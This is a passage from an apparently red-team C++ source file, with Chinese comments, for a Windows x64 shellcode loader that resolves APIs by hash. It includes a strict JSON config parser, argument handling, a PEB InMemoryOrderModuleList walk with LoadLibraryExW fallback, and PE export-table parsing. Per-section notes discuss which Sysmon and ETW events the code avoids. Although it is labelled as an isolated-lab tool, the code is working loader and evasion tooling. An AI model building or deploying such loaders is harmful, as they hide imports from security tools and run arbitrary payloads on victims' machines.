        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接通过
        // 按首字节前缀确定 2/3/4 字节序列；非法前缀长度记 0
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须是 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// toWide：把 UTF-8 路径/模块名转 UTF-16 供 W 版 Win32 API；非法 UTF-8 返回空串（调用方判错）。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    int written = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(),
                                      static_cast<int>(s.size()), &w[0], n);
    if (written != n) return {};
    return w;
}
// hex32：把 32 位值格式化为 8 位小写十六进制，供 --print-hashes 输出。
std::string hex32(uint32_t v) {
    char b[16];
    std::snprintf(b, sizeof(b), "%08x", static_cast<unsigned int>(v));
    return b;
}
```
条件：见卡头前提；本段另需 `stderr` 可写（不可写时静默丢弃日志，不抛异常）与 `MultiByteToWideChar(CP_UTF8)` 可用（Windows 10/11 原生支持）。
检测/噪声：本段只写 `stderr` 自产 JSONL（若被重定向到文件则由调用方 shell 创建/追加文件），不产生内存分配 API 调用或模块加载；日志文本已转义且不含载荷字节、绝对地址或凭据。

### 3. 严格 JSON 对象解析器 `MiniJson`

本段实现仅依赖标准库的 RFC 8259 子集解析器 `MiniJson`：支持字符串（含 `\uXXXX` 与代理对）、数字、布尔、`null`、对象、数组的完整语法校验，限制嵌套深度 32 层并拒绝重复键。只在**顶层对象**（`depth == 1`）提取 `log_level` 与 `shellcode_file` 两个字符串字段，非字符串值记入 `badType/badField` 供上层区分 `E_VERIFY`；嵌套同名键不影响配置，未知顶层键名收集到 `unknown` 供 WARN 日志使用。解析失败返回 `false`，由调用方归 `E_JSON`（退出 3）。

```cpp
// API哈希解析加载器.cpp 第 3/12 段：严格 JSON 对象解析器 MiniJson
// MiniJson 只持有外部文本引用；调用方须保证解析期间 s 存活且不可修改。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    bool badType = false, hasLevel = false, hasShell = false;
    std::string badField, level, shell;
    std::vector<std::string> unknown;
    explicit MiniJson(const std::string& t) : s(t) {}
    // ws 只跳过 RFC 8259 允许的四种空白（空格、TAB、CR、LF），不放宽到 isspace 的 \v/\f。
    void ws() {
        while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p;
    }
    // lit 匹配 true/false/null；匹配成功前移游标并返回 true，否则不动游标。
    bool lit(const char* v) {
        size_t n = std::strlen(v);
        if (p + n > s.size() || s.compare(p, n, v) != 0) return false;
        p += n; return true;
    }
    // hex4 读取 4 位十六进制码元；位数不足或含非十六进制字符返回 false。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s[p++];
            int d = (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                    (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8 把非代理区码点编码为 1–4 字节 UTF-8；调用方已排除非法码点，无失败返回。
    static void appendUtf8(std::string& o, unsigned int cp) {
        if (cp <= 0x7F) { o += static_cast<char>(cp); return; }
        if (cp <= 0x7FF) {
            o += static_cast<char>(0xC0 | (cp >> 6)); o += static_cast<char>(0x80 | (cp & 0x3F)); return;
        }
        if (cp <= 0xFFFF) {
            o += static_cast<char>(0xE0 | (cp >> 12));
            o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); return;
        }
        o += static_cast<char>(0xF0 | (cp >> 18));
        o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F));
        o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F));
    }
    // parseString 解析带双引号字符串并写入解码结果；未闭合、裸控制字符或坏转义返回 false。
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 字符串内不允许未转义控制字符
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            char e = s[p++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b';
            else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n';
            else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {
                unsigned int cp = 0, lo = 0;
                if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF) {  // 高代理必须紧跟 \uDC00–\uDFFF
                    if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                    p += 2;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理非法
                appendUtf8(out, cp);
            } else return false;
        }
        return false;
    }
    // digits 消费至少一位十进制数字；parseNumber 严格拒绝前导零与 NaN/Infinity 等扩展。
    bool digits() {
        if (p >= s.size() || s[p] < '0' || s[p] > '9') return false;
        while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p;
        return true;
    }
    bool parseNumber() {
        if (p < s.size() && s[p] == '-') ++p;
        if (p < s.size() && s[p] == '0') ++p;
        else if (!digits()) return false;
        if (p < s.size() && s[p] == '.') { ++p; if (!digits()) return false; }
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (!digits()) return false;
        }
        return true;
    }
    // extractField 处理顶层 log_level/shellcode_file：字符串存入对应字段，非字符串记 badType 但继续校验语法。
    bool extractField(const std::string& k) {
        if (k == "log_level") hasLevel = true; else hasShell = true;
        if (p < s.size() && s[p] == '"')
            return k == "log_level" ? parseString(level) : parseString(shell);
        badType = true; badField = k;
        return parseValue();
    }
    // parseValue 解析并校验任意 JSON 值；对象拒绝重复键，数组只校验元素语法，深度超 32 拒绝。
    bool parseValue() {
        if (++depth > 32) { --depth; return false; }
        ws(); bool ok = false;
        if (p < s.size()) {
            char c = s[p];
            if (c == '{') {
                ++p; ws(); std::vector<std::string> keys; ok = true;
                if (p < s.size() && s[p] == '}') ++p;
                else for (;;) {
                    std::string k;
                    ws();
                    // 重复键破坏 D02 唯一字段语义，直接判 E_JSON 失败
                    if (!parseString(k) || std::find(keys.begin(), keys.end(), k) != keys.end()) { ok = false; break; }
                    keys.push_back(k); ws();
                    if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                    ws();
                    bool vok = false;
                    if (depth == 1 && (k == "log_level" || k == "shellcode_file")) vok = extractField(k);
                    else {
                        if (depth == 1 && k.size() <= 128 && unknown.size() < 64) unknown.push_back(k);
                        vok = parseValue();
                    }
                    if (!vok) { ok = false; break; }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == '}') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '[') {
                ++p; ws(); ok = true;
                if (p < s.size() && s[p] == ']') ++p;
                else for (;;) {
                    if (!parseValue()) { ok = false; break; }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == ']') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '"') { std::string tmp; ok = parseString(tmp); }
            else if (c == 't') ok = lit("true");
            else if (c == 'f') ok = lit("false");
            else if (c == 'n') ok = lit("null");
            else ok = parseNumber();
        }
        --depth;
        return ok;
    }
    // parse 校验顶层必须是对象（空对象 {} 也合法）并消费完全部文本（拒绝尾随垃圾）。
    bool parse() { ws(); if (p >= s.size() || s[p] != '{') return false; return parseValue() && (ws(), p == s.size()); }
};
```
条件：见卡头前提；输入文本须由 `loadConfig` 先行检查 ≤1 MiB、无 BOM 且通过 `validUtf8`；`MiniJson` 解析期间不修改源字符串，`parse()` 只应调用一次。
检测/噪声：纯内存解析，无文件写入、网络或内存保护变化；解析错误只把简短原因写入后续 `fatal` 的 `err`，不打印配置原文（避免配置中误放敏感串外泄）。

### 4. 命令行选项、`parseArgs` 与句柄守卫

本段定义命令行解析结果 `Options`、用法文本 `usage`、防溢出十进制解析 `parseU32` 和 RAII 句柄包装 `HandleGuard`（禁止拷贝避免重复关闭）。`parseArgs` 支持 D02 覆盖项 `--config`、`--log-level`、`--shellcode-file` 与本卡专有项；遇到未知参数、缺值、空值或越界数值立即抛 `CardError(1, "E_ARG", ...)`，`--help` 打印用法后退出 0，不进入后续配置或内存逻辑。

```cpp
// API哈希解析加载器.cpp 第 4/12 段：命令行选项、parseArgs 与句柄守卫
// Options 只保存命令行显式给出的覆盖值及布尔来源标记；未给出的字段留空，交给 loadConfig 按层补齐。
struct Options {
    std::string configPath, logLevel, shellFile, moduleMode = "auto";
    bool explicitConfig = false, cliLog = false, cliShell = false;
    bool selftest = false, resolveOnly = false, printHashes = false;
    DWORD timeoutMs = 10000;  // 默认等线程 10 秒；--timeout-ms 可调 1..300000
};
// HandleGuard 在析构时关闭有效 Win32 句柄；禁止拷贝/赋值，防止两处析构重复 CloseHandle。
struct HandleGuard {
    HANDLE h = nullptr;
    explicit HandleGuard(HANDLE v = nullptr) : h(v) {}
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
};
// usage：向 stdout 打印命令行选项摘要与隔离边界；无输入参数，无返回值。
void usage() {
    std::printf(
        "API hash resolve loader (R-C2X-183, isolated lab current process only)\n"
        "  --config <file>           JSON config (CLI > CSKF_* env > JSON > macro)\n"
        "  --log-level <L>           DEBUG|INFO|WARN|ERROR\n"
        "  --shellcode-file <path>   self-supplied test shellcode (1B..16MiB, no '..')\n"
        "  --module-mode <m>         auto|peb|gmh (default auto)\n"
        "  --timeout-ms <ms>         payload thread wait, 1..300000 (default 10000)\n"
        "  --selftest                read-only checks; no payload read, alloc or thread\n"
        "  --resolve-only            resolve APIs and audit IAT; no payload execution\n"
        "  --print-hashes            print djb2/ror13/fnv1a constants and exit 0\n"
        "  --help                    print this message\n");
}
// parseU32 解析纯十进制无符号整数；空串、符号、非数字或溢出 uint32_t 均返回 false。
bool parseU32(const char* s, uint32_t& out) {
    if (!s || !*s) return false;
    uint32_t v = 0;
    for (const char* p = s; *p; ++p) {
        if (*p < '0' || *p > '9') return false;
        uint32_t d = static_cast<uint32_t>(*p - '0');
        if (v > (0xFFFFFFFFu - d) / 10u) return false;  // 乘法前预检溢出
        v = v * 10u + d;
    }
    out = v; return true;
}
// parseArgs 顺序扫描 argv；任何参数错误抛 CardError(1,"E_ARG")，--help 直接退出 0。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // need 统一取下一个非空参数值并前移游标 i；缺值或空串即抛 E_ARG。
        auto need = [&](const char* name) -> const char* {
            if (i + 1 >= argc || !argv[i + 1] || !argv[i + 1][0])
                throw CardError(1, "E_ARG", std::string(name) + " requires a non-empty value");
            return argv[++i];
        };
        if (a == "--help") { usage(); std::exit(0); }
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--resolve-only") o.resolveOnly = true;
        else if (a == "--print-hashes") o.printHashes = true;
        else if (a == "--config") { o.configPath = need("--config"); o.explicitConfig = true; }
        else if (a == "--log-level") { o.logLevel = need("--log-level"); o.cliLog = true; }
        else if (a == "--shellcode-file") { o.shellFile = need("--shellcode-file"); o.cliShell = true; }
        else if (a == "--module-mode") {
            o.moduleMode = need("--module-mode");
            if (o.moduleMode != "auto" && o.moduleMode != "peb" && o.moduleMode != "gmh")
                throw CardError(1, "E_ARG", "--module-mode must be auto, peb or gmh");
        } else if (a == "--timeout-ms") {
            uint32_t v = 0;
            if (!parseU32(need("--timeout-ms"), v) || v < 1 || v > 300000)
                throw CardError(1, "E_ARG", "--timeout-ms must be 1..300000");
            o.timeoutMs = static_cast<DWORD>(v);
        } else {
            throw CardError(1, "E_ARG", "unknown argument: " + a.substr(0, 80));
        }
    }
    if (o.selftest && (o.resolveOnly || o.printHashes))
        throw CardError(1, "E_ARG", "--selftest cannot be combined with --resolve-only/--print-hashes");
    return o;
}
```
条件：见卡头前提；`--selftest` 与 `--resolve-only`/`--print-hashes` 互斥，避免语义歧义；命令行路径参数按 UTF-8 解释，后续经 `toWide` 转换，非法 UTF-8 路径在 `loadConfig`/`readPayload` 校验阶段拒绝。
检测/噪声：参数解析只读 `argv` 与标准输出（`--help` 打印文本），不读配置文件、不加载模块、不触碰 shellcode；非法参数在 `main` 记一条 `fatal`（`E_ARG`）后退出 1。

### 5. 配置文件读取、四层合并与 `loadConfig`

本段实现 D02 的编译期默认宏与四层优先级合并。配置路径按 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` 决定；文件层限制 1 MiB、非空、无 UTF-8 BOM、UTF-8 编码合法并通过 `MiniJson` 严格解析与类型检查。随后对 `log_level` 与 `shellcode_file` 执行「命令行 > 非空环境变量 > JSON 字符串 > 默认宏」合并，再统一校验枚举、路径长度与 `..` 段，最后设置日志阈值并输出 `config.loaded` 摘要。

```cpp
// API哈希解析加载器.cpp 第 5/12 段：配置读取、四层合并与 loadConfig
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"  // 隔离靶场默认配置名
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
// RuntimeConfig 为合并并校验后的最终配置，源码后续只读该结构而不重复读环境变量。
struct RuntimeConfig {
    std::string logLevel, shellFile, moduleMode;
    DWORD timeoutMs = 10000;
    bool configLoaded = false;
};
// hasDotDotSegment 检查按 / 或 \ 切分后的任一段是否恰为 ".."，防止相对路径越出工作目录。
bool hasDotDotSegment(const std::string& p) {
    size_t start = 0;
    for (size_t i = 0; i <= p.size(); ++i) {
        if (i == p.size() || p[i] == '/' || p[i] == '\\') {
            if (i - start == 2 && p[start] == '.' && p[start + 1] == '.') return true;
            start = i + 1;
        }
    }
    return false;
}
// validateShellPath 校验 D02 path 约束与本卡安全边界；返回 false 时由调用方归 E_ARG(1)。
bool validateShellPath(const std::string& p) {
    if (p.empty() || p.size() > 260 || !validUtf8(p) || hasDotDotSegment(p)) return false;
    for (unsigned char c : p) if (c < 0x20 || c == 0x7F) return false;  // 拒绝控制字符
    return true;
}
// readConfigText 读取配置文件到 out；默认路径缺失返回 false（跳过文件层），其余错误抛受控异常。
bool readConfigText(const std::wstring& path, bool explicitCfg, std::string& out) {
    DWORD attr = GetFileAttributesW(path.c_str());
    if (attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY))
        throw CardError(1, "E_ARG", "config path is a directory");
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 默认配置不存在允许回退到环境/宏默认值；显式配置缺失按 E_ARG 拒绝
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit config file not found");
            return false;
        }
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    }
    HandleGuard hg(h);  // RAII 统一关闭句柄，异常分支也不会泄漏
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) throw CardError(2, "E_INTERNAL", "GetFileSizeEx failed: " + winErr(GetLastError()));
    if (sz.QuadPart <= 0 || sz.QuadPart > kMaxConfigBytes)
        throw CardError(3, "E_JSON", "config size must be 1..1048576 bytes");
    out.resize(static_cast<size_t>(sz.QuadPart));
    size_t off = 0;
    while (off < out.size()) {
        DWORD got = 0, want = static_cast<DWORD>(std::min<size_t>(out.size() - off, 65536));
        if (!ReadFile(h, &out[off], want, &got, nullptr)) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "config read failed: " + winErr(e));
        }
        if (!got) throw CardError(3, "E_JSON", "config shrank while reading");
        off += got;
    }
    return true;
}
// loadConfig 完成文件层解析、四层合并、格式校验与日志阈值设置；错误按 D02 归类抛出。
RuntimeConfig loadConfig(const Options& o) {
    const char* envCfg = std::getenv("CSKF_CONFIG");
    bool explicitCfg = o.explicitConfig || (envCfg && *envCfg);
    // 配置路径优先级：--config > CSKF_CONFIG > 编译宏；显式来源决定缺失是否报错
    std::string cfgStr = !o.configPath.empty() ? o.configPath : (envCfg && *envCfg) ? envCfg : CSKF_CONFIG_DEFAULT;
    std::wstring cfgW = toWide(cfgStr);
    if (cfgW.empty()) throw CardError(1, "E_ARG", "config path is not valid UTF-8");
    std::string text, jsonLevel, jsonShell;
    bool jsonHasLevel = false, jsonHasShell = false, loaded = false;
    std::vector<std::string> unknown;
    loaded = readConfigText(cfgW, explicitCfg, text);
    if (loaded) {
        // UTF-8 BOM（EF BB BF）按 D02 拒绝；非 UTF-8 或语法/结构非法归 E_JSON
        if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
            static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
            throw CardError(3, "E_JSON", "config contains UTF-8 BOM");
        if (!validUtf8(text)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        MiniJson mj(text);
        if (!mj.parse()) throw CardError(3, "E_JSON", "invalid JSON syntax, duplicate key or non-object root");
        if (mj.badType) throw CardError(3, "E_VERIFY", "config field must be string: " + mj.badField);
        jsonHasLevel = mj.hasLevel; jsonHasShell = mj.hasShell;
        jsonLevel = mj.level; jsonShell = mj.shell; unknown = mj.unknown;
    }
    // mergeStr 严格按 D02 顺序取值；环境变量仅在非空时覆盖下层
    auto mergeStr = [](const std::string& cliVal, bool hasCli, const char* envKey,
                       bool hasJson, const std::string& jsonVal, const char* defVal) -> std::string {
        if (hasCli) return cliVal;
        const char* e = std::getenv(envKey);
        if (e && *e) return std::string(e);
        if (hasJson) return jsonVal;
        return defVal;
    };
    RuntimeConfig cfg;
    cfg.logLevel = mergeStr(o.logLevel, o.cliLog, "CSKF_LOG_LEVEL", jsonHasLevel, jsonLevel, CSKF_LOG_LEVEL_DEFAULT);
    cfg.shellFile = mergeStr(o.shellFile, o.cliShell, "CSKF_SHELLCODE_FILE", jsonHasShell, jsonShell, CSKF_SHELLCODE_FILE_DEFAULT);
    cfg.moduleMode = o.moduleMode; cfg.timeoutMs = o.timeoutMs; cfg.configLoaded = loaded;
    // 最终值统一校验：非法枚举或路径格式一律 E_ARG(1)，不带着坏配置进入解析链
    if (levelOf(cfg.logLevel) < 0) throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    if (!validateShellPath(cfg.shellFile)) throw CardError(1, "E_ARG", "shellcode_file path invalid or contains '..'");
    g_logThreshold = levelOf(cfg.logLevel);  // 校验通过后再改日志阈值
    for (const std::string& k : unknown)
        emitLog(2, "WARN", "config.unknown_field", 0, "unknown config field ignored: " + k);
    if (!loaded) emitLog(2, "WARN", "config.default_missing", 0, "default config missing; macro/env values used");
    emitLog(1, "INFO", "config.loaded", 0, "config loaded: log_level=" + cfg.logLevel +
            " module_mode=" + cfg.moduleMode + " json_loaded=" + (loaded ? "1" : "0"));
    return cfg;
}
```
条件：见卡头前提；本段只读配置文件，不创建或修改它；显式配置文件必须存在且为普通可读文件，默认 `./cskf.json` 缺失时回退到环境变量与编译宏。
检测/噪声：配置文件读取本身不产生 Sysmon 10（Sysmon 10 针对跨进程句柄访问），也不产生 Sysmon 11（本段只读已有配置、不新建文件）；可见行为是文件打开/读取，视主机审计与 EDR 文件策略而定。`config.loaded`/WARN 为自产 JSONL，只含字段名与非敏感选项值。

### 6. PEB 模块遍历、GMH 备选与 `LoadLibraryExW` 回退

本段定义 x64 `LDR_DATA_TABLE_ENTRY` 到 `BaseDllName` 的自定义布局 `LabLdrEntry`、宽字符模块名小写哈希 `hashModuleWide` 与统一的模块获取函数 `acquireModule`。`auto` 模式按 PEB `InMemoryOrderModuleList` 哈希匹配 → `GetModuleHandleW` → `LoadLibraryExW` 的顺序尝试；`peb` 跳过 GMH，`gmh` 从 GMH 开始。`allowLoad` 与 `loadFlags` 区分两种用途：初始模块缺失或 `Ldr` 未初始化时用清单指定的 `DONT_RESOLVE_DLL_REFERENCES` 兜底读导出表；转发目标未加载时传 `loadFlags=0` 正常加载。

```cpp
// API哈希解析加载器.cpp 第 6/12 段：PEB 模块遍历、GMH 与 LoadLibraryExW 回退
// LabLdrEntry 对齐 x64 Windows 10/11 LDR_DATA_TABLE_ENTRY 前部字段；InMemoryOrderLinks 位于 0x10，DllBase 0x30。
struct LabLdrEntry {
    LIST_ENTRY InLoadOrderLinks;          // 0x00
    LIST_ENTRY InMemoryOrderLinks;        // 0x10（链表节点地址指向这里，不是条目首址）
    LIST_ENTRY InInitializationOrderLinks;// 0x20
    PVOID DllBase;                        // 0x30
    PVOID EntryPoint;                     // 0x38
    ULONG SizeOfImage;                    // 0x40（随后 4 字节自然对齐填充）
    UNICODE_STRING FullDllName;           // 0x48
    UNICODE_STRING BaseDllName;           // 0x58（模块短名，用于哈希匹配）
};
static_assert(offsetof(LabLdrEntry, InMemoryOrderLinks) == 0x10, "x64 InMemoryOrderLinks offset");
static_assert(offsetof(LabLdrEntry, DllBase) == 0x30, "x64 DllBase offset");
static_assert(offsetof(LabLdrEntry, BaseDllName) == 0x58, "x64 BaseDllName offset");
// hashModuleWide 按 BaseDllName.Length（字节数）读取 WCHAR，做 ASCII 小写折叠后计算模块哈希。
uint32_t hashModuleWide(const WCHAR* buf, USHORT byteLen) {
    if (!buf || byteLen == 0 || (byteLen & 1)) return 0;
    size_t chars = byteLen / sizeof(WCHAR);
    uint32_t h = hashSeed(kHashAlgo);
    for (size_t i = 0; i < chars; ++i) {
        wchar_t wc = buf[i];
        uint8_t b = (wc >= L'A' && wc <= L'Z') ? static_cast<uint8_t>(wc - L'A' + L'a') : static_cast<uint8_t>(wc & 0xFF);
        h = hashAppend(h, b, kHashAlgo);
    }
    return h;
}
// findModulePeb 遍历 PEB->Ldr->InMemoryOrderModuleList 查找模块哈希；未找到或 Ldr 未初始化返回 nullptr。
PVOID findModulePeb(uint32_t moduleHash, bool* ldrReady = nullptr) {
    if (ldrReady) *ldrReady = false;
    PEB* peb = reinterpret_cast<PEB*>(__readgsqword(0x60));  // x64 gs:[0x60] = PEB 地址
    if (!peb || !peb->Ldr) return nullptr;  // 手工映射或极早期上下文 Ldr 可能尚未就绪
    if (ldrReady) *ldrReady = true;
    LIST_ENTRY* head = &peb->Ldr->InMemoryOrderModuleList;
    if (!head->Flink) return nullptr;
    int count = 0;  // count 限制最多 1024 项，防链表损坏形成死循环
    for (LIST_ENTRY* cur = head->Flink; cur && cur != head && count < kMaxModules; cur = cur->Flink, ++count) {
        // cur 指向 InMemoryOrderLinks；用 CONTAINING_RECORD 回推条目首址
        auto* entry = CONTAINING_RECORD(cur, LabLdrEntry, InMemoryOrderLinks);
        if (!entry->DllBase || !entry->BaseDllName.Buffer) continue;
        if (hashModuleWide(entry->BaseDllName.Buffer, entry->BaseDllName.Length) == moduleHash)
            return entry->DllBase;
    }
    return nullptr;
}
// acquireModule 按 mode 顺序尝试 PEB、GMH 与可选 LoadLibraryExW 回退；成功返回模块基址，失败返回 nullptr。
PVOID acquireModule(uint32_t moduleHash, const std::wstring& fileW, const char* label,
                    const std::string& mode, bool allowLoad, DWORD loadFlags, bool& viaFallback) {
    viaFallback = false;
    PVOID mod = nullptr;
    if (mode != "gmh") {
        bool ldrReady = false;
        mod = findModulePeb(moduleHash, &ldrReady);
        if (mod) {
            emitLog(1, "INFO", "module.found", 0, std::string("module ") + label +
                    (ldrReady ? " located via PEB InMemoryOrderModuleList" : " located"));
            return mod;
        }
    }
    if (mode != "peb") {
        mod = GetModuleHandleW(fileW.c_str());  // GMH 只查已加载模块，不触发新 DLL 映射
        if (mod) {
            emitLog(1, "INFO", "module.found", 0, std::string("module ") + label + " located via GetModuleHandleW");
            return mod;
        }
    }
    if (allowLoad && !fileW.empty()) {
        HMODULE hm = LoadLibraryExW(fileW.c_str(), nullptr, loadFlags);  // 唯一静态导入的模块加载 API
        if (hm) {
            viaFallback = true;
            emitLog(1, "INFO", "module.fallback", 0, std::string("module ") + label +
                    " acquired via LoadLibraryExW flags=0x" + hex32(loadFlags));
            return hm;
        }
    }
    return nullptr;
}
```
条件：见卡头前提；要求 x64 进程且 `gs:[0x60]` 指向当前进程 PEB（Windows 原生用户态进程成立）；普通 EXE `main` 中 `Ldr` 已初始化，手工映射极早期上下文需依赖 GMH/LoadLibraryExW 回退；并发线程同时装卸模块时无锁遍历存在竞争，须在解析完成后或受控阶段进行。
检测/噪声：直接读 `PEB` 与导出模块字符串不调用 `GetProcAddress`，无 `LoadImage` 事件（模块早已加载）；只有回退到 `LoadLibraryExW` 加载新模块时才可能产生 Sysmon 7（`ImageLoad`）或 ETW `ImageLoad`，`module.fallback` 自产日志标明 `flags`。

### 7. PE 导出表边界校验与三张表底层查找

本段实现导出目录视图 `ExportView`、无溢出的 RVA 区间检查 `rvaSpanValid`、有上限的字符串长度查找 `boundedStringLen`、模块导出表打开与合法性检查 `openExportView`，以及按名哈希遍历 `lookupByHash`、按序号查 EAT `lookupByOrdinal` 和转发区间判定 `isForwarderRva`。核心关系为 `EAT[AddressOfNameOrdinals[i]]` 对应 `AddressOfNames[i]`；`NumberOfNames == 0` 时不访问名称数组，仅保留按序号查询能力。

```cpp
// API哈希解析加载器.cpp 第 7/12 段：PE 导出表边界校验与三张表底层查找
// ExportView 缓存导出目录与三张表指针；所有数组指针在使用前均已通过 SizeOfImage 区间校验。
struct ExportView {
    const BYTE* base = nullptr;
    DWORD imageSize = 0, expRva = 0, expSize = 0;
    const IMAGE_EXPORT_DIRECTORY* dir = nullptr;
    const DWORD* funcs = nullptr;
    const DWORD* names = nullptr;
    const WORD* ords = nullptr;
};
// rvaSpanValid 判断 [rva, rva+bytes) 是否完整落在 imageSize 内；用减法避免 32 位加法回绕。
bool rvaSpanValid(DWORD rva, uint64_t bytes, DWORD imageSize) {
    if (bytes == 0) return rva <= imageSize;
    if (bytes > imageSize) return false;
    return rva <= imageSize - static_cast<DWORD>(bytes);
}
// boundedStringLen 在 [start, endAddr) 内最多扫描 maxLen 字节找 NUL；找到写入 outLen，越界或无 NUL 返回 false。
bool boundedStringLen(const BYTE* start, uintptr_t endAddr, size_t maxLen, size_t& outLen) {
    uintptr_t cur = reinterpret_cast<uintptr_t>(start);
    if (cur >= endAddr) return false;
    for (size_t i = 0; i < maxLen; ++i) {
        if (cur + i >= endAddr) return false;
        char c = *reinterpret_cast<const char*>(cur + i);
        if (c == '\0') { outLen = i; return true; }
    }
    return false;
}
// openExportView 校验内存已映射模块的 DOS/NT 签名、PE32+、SizeOfImage 与导出表/三张表 RVA 边界。
bool openExportView(HMODULE mod, ExportView& v) {
    if (!mod) return false;
    const BYTE* base = reinterpret_cast<const BYTE*>(mod);
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;  // 非 MZ 头立即拒绝
    // e_lfanew 在读取 SizeOfImage 前先限制在常见头部范围，防伪造指针越界
    LONG lfanew = dos->e_lfanew;
    if (lfanew < 0x40 || lfanew > 0x100000) return false;
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        return false;  // 只接受 x64 PE32+ 内存映像
    DWORD imageSize = nt->OptionalHeader.SizeOfImage;
    if (!imageSize || !rvaSpanValid(static_cast<DWORD>(lfanew), sizeof(IMAGE_NT_HEADERS64), imageSize)) return false;
    IMAGE_DATA_DIRECTORY edd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!edd.VirtualAddress || edd.Size < sizeof(IMAGE_EXPORT_DIRECTORY)) return false;
    if (!rvaSpanValid(edd.VirtualAddress, edd.Size, imageSize)) return false;
